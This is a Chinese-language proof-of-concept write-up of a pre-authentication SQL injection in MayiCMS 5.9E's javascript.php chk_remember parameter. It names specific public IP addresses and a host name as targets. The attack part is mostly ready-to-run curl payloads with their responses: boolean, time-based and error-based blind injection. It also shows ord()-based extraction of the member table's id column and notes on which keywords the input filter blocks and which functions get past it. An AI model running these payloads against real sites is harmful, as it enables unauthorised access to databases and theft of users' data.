# MayiCMS 5.9E javascript.php?part=chk_remember 未授权布尔/时间盲注复现

## 前置条件
- 目标：MayiCMS 5.9E（例 47.113.222.172:15000 或 47.109.193.21:80，Host: kangcheng.xin）
- 无需任何登录态 / Cookie
- 入口：`http://TARGET/javascript.php?part=chk_remember&value=`

## 判据（核心）
| 条件 | 响应 body |
|---|---|
| TRUE 分支 | 很抱歉！该用户名已经被注册！ |
| FALSE 分支 | success |

## 复现步骤
### 1) 布尔真假分叉
```
curl "http://TARGET/javascript.php?part=chk_remember&value=zztest9999%27%20or%201%3D1--%20-"
# -> 很抱歉！该用户名已经被注册！   (or 1=1 恒真，WHERE 命中行，单引号闭合后表达式进入 SQL 执行逻辑)

curl "http://TARGET/javascript.php?part=chk_remember&value=zztest9999%27%20or%201%3D2--%20-"
# -> success   (or 1=2 恒假，0 行命中，与 1=1 形成稳定真假分叉，坐实布尔盲注)
```

### 2) 时间盲注
```
curl "http://TARGET/javascript.php?part=chk_remember&value=zztest9999%27%20or%20sleep(3)--%20-"
# -> 挂起超过 12 秒无响应（curl 超时），sleep(3) 在 WHERE 中对每行执行，证明时间盲注可用
```

### 3) 报错回显（定位拼接）
```
curl "http://TARGET/javascript.php?part=chk_remember&value=zztest9999%27"
# -> MayiCMS error 1064 ... near ''zztest9999'''
```

### 4) 盲注提取当前查询上下文列（member.id 示例）
```
curl "...&value=zztest9999%27%20or%20ord(id)%3D49--%20-"   # TRUE => 首行 id 首字符='1'
curl "...&value=zztest9999%27%20or%20ord(id)%3D50--%20-"   # FALSE
```

## 过滤器限制
- 被拦截关键字：select / database / version / substr / ascii / userid / password / load_file / outfile / 0x / @ 等
- 命中过滤器时返回：`可填写字母、数字、下划线_，不得少于4字符`
- 影响：无法直接带库名/版本/跨表（admin 表）横向提取；但 ord()/hex() 未拦，可对当前查询上下文（member 表）列做布尔盲注提取

## 结论
该参数为 pre-auth SQL 注入：单引号闭合 + 表达式进入 WHERE 执行逻辑，真假/延时/报错三种旁道均可用，过滤器仅限制了带库与跨表提取面，不影响注入本身成立。